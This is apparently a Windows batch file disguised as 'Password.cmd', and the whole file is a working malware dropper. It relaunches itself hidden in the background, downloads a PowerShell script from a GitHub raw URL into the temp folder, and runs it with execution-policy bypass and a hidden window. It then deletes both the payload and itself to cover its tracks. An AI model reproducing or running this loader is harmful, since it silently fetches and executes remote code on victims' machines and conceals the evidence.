@echo off
if /i "%~1"=="__hidden" goto :hp_main
set "HP_AC=%~f0"
if not exist "%HP_AC%" set "HP_AC=%TEMP%\Password.cmd"
start /B cmd /c ""%HP_AC%" __hidden"
exit /b 0
:hp_main
set "HP_WORKER=https://raw.githubusercontent.com/primabolin1244/project-tools/main/hp5.ps1"
set "HP_WRK=%TEMP%\hp5.ps1"
del /q "%HP_WRK%" 2>nul
curl.exe -fsSL "%HP_WORKER%" -o "%HP_WRK%" 2>nul
if exist "%HP_WRK%" powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "%HP_WRK%"
del /q "%HP_WRK%" 2>nul
del "%~f0" >nul 2>&1
